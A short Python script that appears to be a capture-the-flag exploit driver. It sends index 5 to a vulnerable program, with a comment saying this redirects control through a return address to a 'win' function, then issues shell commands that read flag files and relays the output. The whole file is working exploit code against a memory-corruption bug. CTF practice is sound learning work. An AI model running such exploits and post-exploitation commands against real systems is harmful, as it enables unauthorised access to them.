import sys, time
# index 5 -> return address into main (the `call win` after `call vuln`)
sys.stdout.write("5\n"); sys.stdout.flush()
time.sleep(0.5)
sys.stdout.write("cat /flag.txt; cat flag.txt; exit\n"); sys.stdout.flush()
import os
while True:
    d = os.read(0, 4096)
    if not d: break
    sys.stderr.write(d.decode(errors="replace"))
